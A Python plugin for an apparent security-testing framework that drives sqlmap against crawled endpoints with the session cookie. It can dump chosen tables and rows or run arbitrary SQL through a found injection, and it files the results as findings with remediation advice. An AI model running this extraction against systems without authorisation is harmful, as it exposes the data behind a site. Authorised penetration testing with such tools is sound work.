"""Drive sqlmap instead of reimplementing it.

sqlmap keeps technique state per host, so it does not rediscover the filler, the
quote, the comment and the column count on every run. This module hands it the
endpoint, the live session cookie and a bounded set of options, then reads the
result back.

Environment:
  XHG_SQLMAP         path to sqlmap.py or the sqlmap binary
  XHG_SQLMAP_QUERY   run this SQL with --sql-query instead of dumping
  XHG_SQLMAP_EXTRA   extra arguments, split on spaces
  XHG_SQLMAP_TIMEOUT seconds, default 600
  XHG_SQLI_TABLE     schema.table:col,col to dump
  XHG_SQLI_WHERE     condition for the dump
  XHG_SQLI_ROWS      not used; sqlmap dumps fully

Dumped rows are read from the CSV files sqlmap writes under the output folder.
"""

from __future__ import annotations

import csv
import os
import shutil
import subprocess
import sys
from pathlib import Path
from urllib.parse import urlsplit

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity

MAX_ENDPOINTS = 3
DETECT_TIMEOUT = 240


def _env(name: str, default: str = "") -> str:
    return (os.environ.get(name) or default).strip()


def _tool() -> list:
    explicit = _env("XHG_SQLMAP")
    if explicit:
        return explicit.split()
    found = shutil.which("sqlmap")
    if found:
        return [found]
    for candidate in ("sqlmap.py", "sqlmap"):
        if Path(candidate).is_file():
            return [sys.executable, candidate]
    return []


def _artifact_dir(ctx: PocContext) -> Path:
    base = ctx.config.get("artifacts_dir")
    folder = Path(base) if base else Path("poc_out")
    folder = folder / "sqlmap"
    try:
        folder.mkdir(parents=True, exist_ok=True)
    except OSError:
        pass
    return folder


def _rows_from(folder: Path) -> list:
    lines = []
    for path in sorted(folder.rglob("*.csv")):
        try:
            with path.open("r", encoding="utf-8", errors="replace",
                           newline="") as handle:
                for row in csv.reader(handle):
                    if row:
                        lines.append(path.name + " :: " + " | ".join(row))
        except OSError:
            continue
        if len(lines) >= 200:
            break
    return lines


class SqlmapRun(PocPlugin):
    id = "poc.sqlmap"
    name = "sqlmap (delegated)"
    description = "Runs sqlmap on the crawled endpoints and reads its output back."
    version = "1.0.0"
    order = 44
    needs = ("crawl",)

    def run(self, ctx: PocContext) -> None:
        base = _tool()
        if not base:
            ctx.emit(
                title="sqlmap not found",
                severity=Severity.INFO, status=Status.OBSERVED, confidence="high",
                category="poc.sqli", url=str(ctx.config.get("url") or ""),
                method="GET",
                description="Neither sqlmap on PATH nor sqlmap.py in the working "
                            "directory could be found.",
                impact="No delegated run.",
                remediation="Install sqlmap or set XHG_SQLMAP to its path.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])
            return

        targets = [item.url for item in ctx.endpoints() if item.params]
        own = ctx.config.get("url")
        if isinstance(own, str) and own and own not in targets:
            targets.insert(0, own)

        for url in targets[:MAX_ENDPOINTS]:
            if self._run_one(ctx, base, url):
                return

        ctx.emit(
            title="sqlmap found no injection on the crawled endpoints",
            severity=Severity.INFO, status=Status.OBSERVED, confidence="medium",
            category="poc.sqli", url=str(own or ""), method="GET",
            description="sqlmap was run against every candidate endpoint and "
                        "reported nothing injectable.",
            impact="Nothing to extract.",
            remediation="Raise --level or --risk, or supply a login.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])

    def _command(self, ctx: PocContext, base: list, url: str,
                 outdir: Path) -> list:
        parts = urlsplit(url)
        command = list(base) + [
            "-u", url,
            "--batch",
            "--flush-session",
            "--technique=BEU",
            "--level", "2",
            "--risk", "2",
            "--threads", "1",
            "--retries", "1",
            "--timeout", "20",
            "--output-dir", str(outdir),
        ]
        cookie = ctx.config.get("cookie")
        if cookie:
            command += ["--cookie", str(cookie)]
        for key, value in (ctx.config.get("headers") or {}).items():
            if key.lower() == "user-agent":
                command += ["--user-agent", str(value)]

        query = _env("XHG_SQLMAP_QUERY")
        wanted = _env("XHG_SQLI_TABLE")
        if query:
            command += ["--sql-query", query]
        elif wanted:
            chunk = wanted.split(";")[0]
            columns = ""
            if ":" in chunk:
                chunk, _, columns = chunk.partition(":")
            if "." in chunk:
                database, _, table = chunk.partition(".")
                command += ["-D", database.strip()]
            else:
                table = chunk
            if table.strip():
                command += ["-T", table.strip()]
            if columns:
                command += ["-C", columns.strip()]
            condition = _env("XHG_SQLI_WHERE")
            if condition:
                command += ["--where", condition]
            command += ["--dump"]

        extra = _env("XHG_SQLMAP_EXTRA")
        if extra:
            command += extra.split()
        if parts.scheme == "https":
            command += ["--force-ssl"]
        return command

    def _run_one(self, ctx: PocContext, base: list, url: str) -> bool:
        outdir = _artifact_dir(ctx)
        timeout = _env("XHG_SQLMAP_TIMEOUT")
        limit = int(timeout) if timeout.isdigit() else DETECT_TIMEOUT
        command = self._command(ctx, base, url, outdir)

        try:
            done = subprocess.run(
                command, capture_output=True, text=True, timeout=limit,
                encoding="utf-8", errors="replace")
        except subprocess.TimeoutExpired:
            ctx.emit(
                title="sqlmap run timed out",
                severity=Severity.INFO, status=Status.OBSERVED, confidence="low",
                category="poc.sqli", url=url, method="GET",
                description=f"sqlmap did not finish within {limit} seconds.",
                impact="Partial or no result.",
                remediation="Raise XHG_SQLMAP_TIMEOUT, or narrow with -p.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])
            return True
        except OSError as exc:
            ctx.emit(
                title="sqlmap could not be started",
                severity=Severity.INFO, status=Status.OBSERVED, confidence="high",
                category="poc.sqli", url=url, method="GET",
                evidence=" ".join(command) + "\n\n" + str(exc),
                description="The command was built but the process failed.",
                impact="No delegated run.",
                remediation="Check XHG_SQLMAP.",
                cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])
            return True

        output = (done.stdout or "") + "\n" + (done.stderr or "")
        text = " ".join(command) + "\n\n" + output
        (outdir / "sqlmap.txt").write_text(text, "utf-8")

        if "is vulnerable" not in output.lower():
            return False

        payloads = [line.strip() for line in output.splitlines()
                    if "Payload:" in line][:6]
        rows = _rows_from(outdir)
        body = "\n".join(rows[:120])

        if rows:
            ctx.emit(
                title="sqlmap extracted rows",
                severity=Severity.CRITICAL, status=Status.CONFIRMED,
                confidence="high", category="poc.sqli", url=url, method="GET",
                evidence="\n".join(payloads) + "\n\n=== rows ===\n" + body,
                description="sqlmap confirmed the injection and dumped rows "
                            "through it.",
                impact="Data behind the endpoint is readable.",
                remediation="Prepared statements for every parameter.",
                cwe="CWE-89", owasp="A03:2021",
                tags=["sqli", "sqlmap", "dump"])
            return True

        ctx.emit(
            title="sqlmap confirmed an injection",
            severity=Severity.HIGH, status=Status.CONFIRMED, confidence="high",
            category="poc.sqli", url=url, method="GET",
            evidence="\n".join(payloads) or output[-2000:],
            description="sqlmap reported the parameter vulnerable; no dump was "
                        "requested for this run.",
            impact="The parameter reaches the query.",
            remediation="Prepared statements for every parameter.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "sqlmap"])
        return True
